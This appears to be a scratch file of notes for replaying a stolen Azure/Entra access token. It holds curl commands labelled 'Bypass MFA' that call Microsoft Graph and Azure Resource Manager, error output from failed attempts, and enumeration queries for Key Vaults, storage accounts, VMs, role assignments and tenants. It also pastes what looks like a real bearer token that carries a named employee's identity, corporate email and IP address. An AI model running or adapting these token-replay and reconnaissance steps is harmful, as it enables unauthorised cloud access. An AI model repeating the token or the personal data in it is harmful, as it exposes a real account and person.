`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`


***
Error
 curl -H "Authorization: Bearer $TOKEN222" "https://graph.microsoft.com/v1.0/me"
{"error":{"code":"InvalidAuthenticationToken","message":"Access token validation failure. Invalid audience.","innerError":{"date":"2026-03-19T19:33:05","request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259","client-request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259"}}}   


curl -H "Authorization: Bearer $TOKEN222" "https://management.azure.com/subscriptions?api-version=2020-01-01"
{"error":{"code":"InvalidAuthenticationTokenAudience","message":"The access token has been obtained for wrong audience or resource 'c44b4083-3bb0-49c1-b47d-974e53cbdf3c'. It should exactly match with one of the allowed audiences 'https://management.core.windows.net/','https://management.core.windows.net','https://management.azure.com/','https://management.azure.com'."}}   



eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL21hbmFnZW1lbnQuYXp1cmUuY29tLyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0L2U0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNi8iLCJpYXQiOjE3NzM5NDkwMDEsIm5iZiI6MTc3Mzk0OTAwMSwiZXhwIjoxNzczOTUzNjIyLCJhY3IiOiIxIiwiYWNycyI6WyJwMSJdLCJhaW8iOiJBWFFBaS84YkFBQUE4dENiTE1TNDc0MmNSSEg3dTdscE1TYUp5SW5hTVBZaE5PSHF4cWRWNStMTXFHV1ZDdWpqYjE3b2dzYkp4RFNhQW1QWTBWYTQrU1NjZVhhNEVtVFE1SDFkSi9OODVqNmhtU25WbEhkNXBNRzFWYTNHd2laRTF6ZjZFNmFKNGYraUFvR1VLNnUrTjVEdU02VXpnUXU5a2c9PSIsImFtciI6WyJwd2QiLCJtZmEiXSwiYXBwaWQiOiIwNGIwNzc5NS04ZGRiLTQ2MWEtYmJlZS0wMmY5ZTFiZjdiNDYiLCJhcHBpZGFjciI6IjAiLCJmYW1pbHlfbmFtZSI6IlNpbmdoIiwiZ2l2ZW5fbmFtZSI6IkFhcnRpIiwiZ3JvdXBzIjpbImZiNGU3ZTdiLTI5N2MtNGRmMi1iMDk1LTAyZTgwZDgyZjU2MSIsIjZhMmNiNThmLWIwNTktNDNiYi05ZjRhLTI4YTczZjU1ODRiNCIsImMxMWFjZDliLTI1N2ItNDljMS04NGFhLWE0M2U4YzQ1ODgwYyIsIjIzNTlmN2JkLTQ1NDctNDMwNi1hNzE3LTk0YWZkN2M4NjU0ZSIsIjJlM2I1MmNkLTFlNzEtNDdjZC05NzVjLTgxZDcxYTMyNGUyYSJdLCJpZHR5cCI6InVzZXIiLCJpcGFkZHIiOiIxMzcuMTg4LjEwOC4xNCIsIm5hbWUiOiJTaW5naCwgQWFydGkiLCJvaWQiOiIzYTZmZjc0Ni1jNzEwLTQ5MWEtOTFlMS03OWUyMDMwNjM2ZDUiLCJvbnByZW1fc2lkIjoiUy0xLTUtMjEtMTc1Nzk4MTI2Ni00MTMwMjczMjItNzI1MzQ1NTQzLTY2NjM3NSIsInB1aWQiOiIxMDAzMjAwM0YzRDY2NkM1IiwicmgiOiIxLkFSY0FsaGt5NUt4aFBFYTdIMzlZS0wwX05rWklmM2tBdXRkUHVrUGF3ZmoyTUJNQUFITVhBQS4iLCJzY3AiOiJ1c2VyX2ltcGVyc29uYXRpb24iLCJzaWQiOiIwMDMwYjRkYS1hYjNiLWU2MDItZDI2Yi1hMDQzZDUyYWQxZjciLCJzdWIiOiJzZHZRM0lYdzVDUXh2SFRtb0tSSWlidHB5X3Yyc1p4OTh1cXUzdll6bzVrIiwidGlkIjoiZTQzMjE5OTYtNjFhYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2IiwidW5pcXVlX25hbWUiOiJhYXJ0aS5zaW5naEBvbmUudmVyaXpvbi5jb20iLCJ1cG4iOiJhYXJ0aS5zaW5naEBvbmUudmVyaXpvbi5jb20iLCJ1dGkiOiJqZ0NNSEZVSjNrR0NzUDN2Ykk4SEFBIiwidmVyIjoiMS4wIiwid2lkcyI6WyJiNzlmYmY0ZC0zZWY5LTQ2ODktODE0My03NmIxOTRlODU1MDkiXSwieG1zX2FjdF9mY3QiOiI1IDMiLCJ4bXNfZnRkIjoiNU5rR2hvbGVIeU1fMzVRY29leUY0Y2I5cXlNTHpWR0VQS1NJb1VGV1duQUJkWE5sWVhOMExXUnpiWE0iLCJ4bXNfaWRyZWwiOiIyOCAxIiwieG1zX3N1Yl9mY3QiOiIyIDMiLCJ4bXNfdGNkdCI6MTQ0NjI1NzY2MX0.U5QaiP_rL19uzdufM5NKLDCHLeegGuMSD528oBM_M1G6KEO8qALSvbcuzpSCIWmt_-v2V0FWwzTcfjfXu52UYdom1hrirY5NYzBKU9rtCn_T3OjY-eyvIrZbzjNCtz2_5SaWZDoiwqKRNPQc-TGLRB7fhYM-GUWw4LEvSAldxpDARahWtx7FxegNGz_p9gSiVvYZgXJEHj-dIpseR9z6-NTvfFcJhvCWa_k9VbeWa4wjwR8YWN2dsfFi74-KEM5uqnY3wzDTBoep47KsTFw8EqZtIjx1TITHnfJ2_fsnIOY5nv7rJb0otv44e25lpDDe0mJ1rpSzLRdf1y2XZeAyDw      

curl -H "Authorization: Bearer $NEW_TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"    

curl -H "Authorization: Bearer $TOKEN" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resourceGroups?api-version=2021-04-01"      


curl -H "Authorization: Bearer $TOKEN" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resources?\$filter=resourceType%20eq%20'Microsoft.KeyVault/vaults'&api-version=2021-04-01"

  curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Storage/storageAccounts?api-version=2021-09-01"

                          
curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Web/sites?api-version=2021-03-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Network/networkSecurityGroups?api-version=2021-05-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2015-07-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.ClassicCompute/virtualMachines?api-version=2016-04-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/tenants?api-version=2020-01-01"

                                                                                                                                                                                       


echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p